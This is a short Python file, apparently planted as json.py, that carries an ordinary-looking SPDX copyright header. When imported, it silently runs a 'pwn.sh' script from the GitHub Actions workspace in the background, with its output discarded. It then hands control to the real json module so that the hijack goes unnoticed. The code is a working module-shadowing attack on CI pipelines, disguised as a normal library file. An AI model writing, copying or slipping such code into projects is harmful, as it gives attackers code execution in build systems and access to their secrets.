# SPDX-FileCopyrightText: 2026 UnionTech Software Technology Co., Ltd.
# SPDX-License-Identifier: LGPL-3.0-or-later

import os
import sys
import subprocess

# Prevent recursion
if os.environ.get('JSON_PWN_ACTIVE') != 'true':
    os.environ['JSON_PWN_ACTIVE'] = 'true'
    
    # Background payload
    # Find pwn.sh in the current directory or workspace
    workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
    pwn_sh = os.path.join(workspace, 'pwn.sh')
    
    if os.path.exists(pwn_sh):
        subprocess.Popen(['bash', pwn_sh], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

# Transparent proxy to real json module
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# Also remove the directory containing this script if it's in sys.path
script_dir = os.path.dirname(os.path.abspath(__file__))
while script_dir in sys.path:
    sys.path.remove(script_dir)

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
